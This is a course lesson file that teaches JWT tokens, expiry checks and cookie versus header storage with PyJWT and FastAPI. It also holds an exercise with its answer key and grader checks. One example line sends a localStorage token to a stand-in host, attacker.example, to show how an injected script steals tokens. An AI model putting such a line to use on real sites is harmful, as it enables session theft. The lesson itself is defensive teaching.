import type { Lesson } from "@/lib/types";
import { JWT_FILES } from "../jwt";

const files = JWT_FILES;

export const lesson: Lesson = {
  n: 36,
  title: "Tokens, sessions and expiry",
  skill: "Authentication",
  topics: [
    {
      short: "What a token contains",
      head: "A token is signed proof of who you are, sent with every request after login",
      concept: [
        "HTTP forgets everything between requests, so after login the server gives the client a token, and the client sends it with each request. A JWT (JSON Web Token) is three parts joined by dots: a header, a payload of claims such as sub (the user's id, as text) and exp (when it expires), and a signature.",
        "The header and payload are only base64-encoded, not encrypted: anyone holding the token can read them. The signature is made with a secret key only your server knows, so nobody can change the payload without the signature failing. PyJWT makes and checks them: jwt.encode(claims, SECRET, algorithm=\"HS256\") and jwt.decode(token, SECRET, algorithms=[\"HS256\"]).",
      ],
      why: "Without a token, the client would have to send the password with every request. A token proves who's asking, can expire, and never contains the password.",
      whyCode: `Authorization: Bearer eyJhbGciOiJIUzI1NiIs...`,
      example: `import base64, json
import jwt

SECRET = "change-me"
token = jwt.encode({"sub": "1", "name": "Asha"}, SECRET, algorithm="HS256")
header, payload, signature = token.split(".")
print(token.count("."), "dots")
print(json.loads(base64.urlsafe_b64decode(payload + "==")))
print(jwt.decode(token, SECRET, algorithms=["HS256"]))`,
      walk: [
        [[1], "These exercises use a small copy of PyJWT; on your computer, pip install pyjwt."],
        [[4], "Make a token for user 1. sub is the user's id, as text."],
        [[5, 6], "Three parts."],
        [[7], "Anyone can read the payload without the secret."],
        [[8], "decode checks the signature, then returns the claims."],
      ],
      realTitle: "a changed token is refused",
      real: "If someone edits the payload to say they're user 2, the signature no longer matches, and decode raises an error your API turns into 401.",
      realCode: `import base64, json
import jwt

SECRET = "change-me"
header, payload, signature = jwt.encode({"sub": "1"}, SECRET, algorithm="HS256").split(".")
forged = base64.urlsafe_b64encode(json.dumps({"sub": "2"}).encode()).decode().rstrip("=")
try:
    jwt.decode(f"{header}.{forged}.{signature}", SECRET, algorithms=["HS256"])
except jwt.InvalidTokenError as error:
    print(type(error).__name__, error)`,
      realNote: "All of PyJWT's errors are kinds of jwt.InvalidTokenError, so one except catches them all.",
      uses: ["API requests after login", "Mobile apps", "Calls between your own services"],
      slip: "You put private data in the token.",
      slipCode: `import base64, json
import jwt

token = jwt.encode({"sub": "1", "pan": "ABCDE1234F"}, "change-me", algorithm="HS256")
print(json.loads(base64.urlsafe_b64decode(token.split(".")[1] + "==")))`,
      slipSee: "ABCDE1234F",
      slipFix: "anyone with the token can read the payload. Put only the user's id and expiry in it, and look anything else up on the server.",
      q: { ask: "Who can read a JWT's payload?", options: ["Anyone who has the token", "Only the server", "Nobody"], right: 0, why: "It's encoded, not encrypted." },
      remember: "A JWT is header.payload.signature. The payload is readable; the signature stops changes. Only id and expiry go in.",
      link: { name: "jwt.io: introduction to JSON Web Tokens", url: "https://jwt.io/introduction", time: "10 min" },
      checks: {
        example: { files, prints: "2 dots\n{'sub': '1', 'name': 'Asha'}\n{'sub': '1', 'name': 'Asha'}" },
        real: { files, prints: "InvalidSignatureError Signature verification failed" },
        slip: { files, prints: "{'sub': '1', 'pan': 'ABCDE1234F'}" },
      },
    },
    {
      short: "Expiry and refresh",
      head: "Every token expires; the API checks expiry on every request",
      concept: [
        "Put exp in the payload: datetime.now(timezone.utc) + timedelta(minutes=30). jwt.decode raises ExpiredSignatureError once that time has passed, and your API answers 401, so the client signs in again. A stolen token is then only useful for a short time.",
        "Because short tokens mean signing in often, many apps also issue a refresh token: a longer-lived one, used only to get a new access token, and stored in the database so it can be revoked on logout. For this project, a 30-minute access token and signing in again is enough.",
      ],
      why: "A token with no expiry works forever. If it leaks, from a log, a shared screen or a stolen laptop, there's no way to stop it short of changing the secret for everyone.",
      whyCode: `{"sub": "1"}   # valid forever`,
      example: `from datetime import datetime, timedelta, timezone
import jwt

SECRET = "change-me"

def make_token(user_id, minutes=30):
    exp = datetime.now(timezone.utc) + timedelta(minutes=minutes)
    return jwt.encode({"sub": str(user_id), "exp": exp}, SECRET, algorithm="HS256")

print(jwt.decode(make_token(1), SECRET, algorithms=["HS256"])["sub"])
try:
    jwt.decode(make_token(1, minutes=-1), SECRET, algorithms=["HS256"])
except jwt.ExpiredSignatureError as error:
    print(error)`,
      walk: [
        [[6], "Expires 30 minutes from now, in UTC."],
        [[7], "sub must be text, so the id goes through str()."],
        [[9], "A fresh token decodes."],
        [[10, 11, 12, 13], "A token that expired a minute ago is refused."],
      ],
      realTitle: "a dependency that finds the current user",
      real: "Every private route needs the user, so one dependency reads the Authorization header, decodes the token, and answers 401 for anything wrong. Routes just add user_id: int = Depends(current_user).",
      realCode: `from fastapi import Depends, FastAPI, Header, HTTPException
from fastapi.testclient import TestClient
import jwt

SECRET = "change-me"

def current_user(authorization: str | None = Header(default=None)) -> int:
    if not authorization or not authorization.startswith("Bearer "):
        raise HTTPException(401, "Sign in first", headers={"WWW-Authenticate": "Bearer"})
    try:
        claims = jwt.decode(authorization.removeprefix("Bearer "), SECRET, algorithms=["HS256"])
    except jwt.ExpiredSignatureError:
        raise HTTPException(401, "Token expired", headers={"WWW-Authenticate": "Bearer"})
    except jwt.InvalidTokenError:
        raise HTTPException(401, "Invalid token", headers={"WWW-Authenticate": "Bearer"})
    return int(claims["sub"])

app = FastAPI()

@app.get("/me")
def me(user_id: int = Depends(current_user)):
    return {"user_id": user_id}

client = TestClient(app)
token = jwt.encode({"sub": "1"}, SECRET, algorithm="HS256")
print(client.get("/me", headers={"Authorization": f"Bearer {token}"}).json())
print(client.get("/me").status_code)`,
      realNote: "The WWW-Authenticate header tells clients a Bearer token is expected.",
      uses: ["Every private route", "Logging out after a while", "Limiting damage from a leaked token"],
      slip: "You put the id in sub as a number.",
      slipCode: `import jwt

token = jwt.encode({"sub": 1}, "change-me", algorithm="HS256")
jwt.decode(token, "change-me", algorithms=["HS256"])`,
      slipSee: "Subject must be a string",
      slipFix: "PyJWT requires sub to be text. Write \"sub\": str(user_id), and int(claims[\"sub\"]) when you read it.",
      q: { ask: "A request comes with an expired token. What should the API answer?", options: ["401", "403", "200 with old data"], right: 0, why: "Not signed in any more." },
      remember: "exp on every token. Decode in one dependency; any error is 401.",
      checks: {
        example: { files, prints: "1\nSignature has expired" },
        real: { files, prints: "{'user_id': 1}\n401" },
        slip: { files, error: "Subject must be a string" },
      },
    },
    {
      short: "Cookies or headers",
      head: "Send the token in a header for APIs and apps, or a protected cookie for websites",
      concept: [
        "With a header, the client stores the token and adds Authorization: Bearer <token> to each request. This suits mobile apps, scripts and other services. In a browser, the JavaScript must keep the token somewhere, and anything a script can read, an injected script can steal.",
        "With a cookie, the server sends Set-Cookie and the browser adds it to every request to your site automatically. Set HttpOnly, so JavaScript can't read it; Secure, so it only travels over HTTPS; and SameSite=Lax or Strict, so other sites can't make the browser send it for them.",
      ],
      why: "Where the token lives decides who can steal it. Choosing the right place, with the right flags, removes whole kinds of attack.",
      whyCode: `Set-Cookie: token=...; HttpOnly; Secure; SameSite=Strict`,
      example: `from fastapi import FastAPI, Response
from fastapi.testclient import TestClient

app = FastAPI()

@app.post("/login")
def login(response: Response):
    response.set_cookie("token", "eyJ...", httponly=True, secure=True, samesite="strict", max_age=1800)
    return {"ok": True}

print(TestClient(app).post("/login").headers["set-cookie"])`,
      walk: [
        [[6], "Ask FastAPI for the response, so the route can set a cookie on it."],
        [[7], "HttpOnly, Secure and SameSite, and it expires with the token after 30 minutes."],
        [[10], "The header the browser receives."],
      ],
      realTitle: "reading the cookie back",
      real: "On later requests, a Cookie parameter reads it. The rest of the dependency is the same as with a header.",
      realCode: `from fastapi import Cookie, FastAPI
from fastapi.testclient import TestClient

app = FastAPI()

@app.get("/me")
def me(token: str | None = Cookie(default=None)):
    return {"has_token": token is not None}

client = TestClient(app)
print(client.get("/me", headers={"Cookie": "token=eyJ..."}).json())
print(client.get("/me").json())`,
      realNote: "A browser sends the Cookie header itself; here the test sends it by hand.",
      uses: ["Website sign-in: cookies", "Mobile apps and scripts: headers", "Your document API: headers, used from /docs"],
      slip: "You keep the token where any script can read it.",
      slipCode: `// in the browser
localStorage.setItem("token", token)
// any script injected into the page can now run:
fetch("https://attacker.example/steal?t=" + localStorage.getItem("token"))`,
      slipSee: "localStorage.getItem(\"token\")",
      slipFix: "for a website, use an HttpOnly cookie, which scripts can't read. Keep headers for apps and services.",
      q: { ask: "Which cookie flag stops JavaScript from reading the token?", options: ["HttpOnly", "Secure", "SameSite"], right: 0, why: "Secure is HTTPS-only; SameSite limits other sites." },
      remember: "Headers for apps and services. Cookies with HttpOnly, Secure and SameSite for websites.",
      link: { name: "MDN: using HTTP cookies", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies", time: "10 min: read Security" },
      checks: {
        example: { prints: "token=eyJ...; HttpOnly; Max-Age=1800; Path=/; SameSite=strict; Secure" },
        real: { prints: "{'has_token': True}\n{'has_token': False}" },
      },
    },
  ],
  restText: "With login returning a short-lived token and one dependency checking it, every route can now know who's asking.",
  later: [
    { name: "Using the user in every query", why: "Showing people only their own documents.", when: "Lesson 37" },
    { name: "Keeping SECRET out of your code", why: "Environment variables and secrets.", when: "Lesson 44" },
  ],
  skip: [
    { name: "Building your own OAuth server", why: "On this week's skip list." },
    { name: "Public-key tokens (RS256)", why: "For tokens checked by other services; HS256 suits one API." },
    { name: "CSRF tokens", why: "Needed for cookie sign-in on websites; SameSite covers most cases for now." },
  ],
  exercise: {
    kind: "code",
    title: "Tokens for the document API",
    text: "Finish make_token(user_id), which returns a token with sub and an exp 30 minutes away, and current_user, which reads a Bearer token and returns the user's id as an int. Missing, invalid or expired tokens get 401: say \"Token expired\" for expired ones and \"Sign in first\" otherwise.",
    file: "main.py",
    files,
    packages: ["fastapi"],
    starter: `from datetime import datetime, timedelta, timezone
from fastapi import Depends, FastAPI, Header, HTTPException
import jwt

SECRET = "change-me"

def make_token(user_id: int) -> str:
    return str(user_id)

def current_user(authorization: str | None = Header(default=None)) -> int:
    return int(authorization)

app = FastAPI()

@app.get("/me")
def me(user_id: int = Depends(current_user)):
    return {"user_id": user_id}
`,
    answer: `from datetime import datetime, timedelta, timezone
from fastapi import Depends, FastAPI, Header, HTTPException
import jwt

SECRET = "change-me"

def make_token(user_id: int) -> str:
    exp = datetime.now(timezone.utc) + timedelta(minutes=30)
    return jwt.encode({"sub": str(user_id), "exp": exp}, SECRET, algorithm="HS256")

def current_user(authorization: str | None = Header(default=None)) -> int:
    if not authorization or not authorization.startswith("Bearer "):
        raise HTTPException(401, "Sign in first")
    try:
        claims = jwt.decode(authorization.removeprefix("Bearer "), SECRET, algorithms=["HS256"])
    except jwt.ExpiredSignatureError:
        raise HTTPException(401, "Token expired")
    except jwt.InvalidTokenError:
        raise HTTPException(401, "Sign in first")
    return int(claims["sub"])

app = FastAPI()

@app.get("/me")
def me(user_id: int = Depends(current_user)):
    return {"user_id": user_id}
`,
    hints: [
      "make_token: exp = datetime.now(timezone.utc) + timedelta(minutes=30), then jwt.encode({\"sub\": str(user_id), \"exp\": exp}, SECRET, algorithm=\"HS256\").",
      "current_user: if the header is missing or doesn't start with \"Bearer \", raise HTTPException(401, \"Sign in first\").",
      "Decode with jwt.decode(..., algorithms=[\"HS256\"]). Catch jwt.ExpiredSignatureError first, then jwt.InvalidTokenError.",
    ],
    mode: "script",
    runLabel: "Check my API",
    runs: [{ checks: [
      { say: "make_token(1) should return a token whose sub is \"1\".", test: "jwt.decode(make_token(1), SECRET, algorithms=['HS256'])['sub'] == '1'" },
      { say: "The token should expire about 30 minutes from now.", test: "1700 < jwt.decode(make_token(1), SECRET, algorithms=['HS256'])['exp'] - __import__('time').time() <= 1800" },
      { say: "GET /me with a Bearer token from make_token(7) should return {\"user_id\": 7}.", test: "client.get('/me', headers={'Authorization': 'Bearer ' + make_token(7)}).json() == {'user_id': 7}" },
      { say: "No token should get 401 \"Sign in first\".", test: "(lambda r: r.status_code == 401 and r.json()['detail'] == 'Sign in first')(client.get('/me'))" },
      { say: "A token signed with a different secret should get 401 \"Sign in first\".", test: "(lambda r: r.status_code == 401 and r.json()['detail'] == 'Sign in first')(client.get('/me', headers={'Authorization': 'Bearer ' + jwt.encode({'sub': '1'}, 'wrong', algorithm='HS256')}))" },
      { say: "An expired token should get 401 \"Token expired\".", test: "(lambda r: r.status_code == 401 and r.json()['detail'] == 'Token expired')(client.get('/me', headers={'Authorization': 'Bearer ' + jwt.encode({'sub': '1', 'exp': 1}, SECRET, algorithm='HS256')}))" },
    ] }],
  },
  build: {
    title: "Return a token from login",
    text: "Make POST /login return a token, and protect your document routes with current_user. /docs has an Authorize button where you paste the token.",
    needsComputer: true,
    steps: "pip install pyjwt && pip freeze > requirements.txt\npython -c \"import secrets; print(secrets.token_urlsafe(32))\"   # a strong SECRET",
    tasks: [
      "Make login return {\"access_token\": ..., \"token_type\": \"bearer\"} with a 30-minute expiry",
      "Add current_user in security.py and use it on every document route",
      "Read SECRET from an environment variable, using a long random value",
      "In /docs, sign in, paste the token into Authorize, and call a private route",
      "Commit and push, with no secret in the code",
    ],
    proof: { label: "Paste the claims of one of your tokens", help: "Decode the middle part at jwt.io: only sub and exp should be there." },
  },
  check: [
    { ask: "Why is the user's id safe in a token but a PAN number isn't?", options: ["Anyone with the token can read its payload", "Ids are encrypted", "Tokens can't hold numbers"], right: 0, why: "Only put what's harmless to read." },
    { ask: "What stops someone changing sub to another user's id?", options: ["The signature no longer matches", "The expiry", "base64"], right: 0, why: "Only your secret can make a valid signature." },
  ],
  explain: "Follow a request from login, through the token, to a private route, saying where the token is checked and what happens when it's expired.",
  practice: [
    { ask: "What does exp in a token do?", options: ["Makes decode refuse it after that time", "Encrypts it", "Names the user"], right: 0, why: "ExpiredSignatureError, then 401." },
    { ask: "Which header carries a bearer token?", options: ["Authorization: Bearer <token>", "Cookie: bearer", "X-Token"], right: 0, why: "The standard header." },
    { ask: "Which cookie flag means it's only sent over HTTPS?", options: ["Secure", "HttpOnly", "Path"], right: 0, why: "HttpOnly hides it from scripts." },
  ],
};
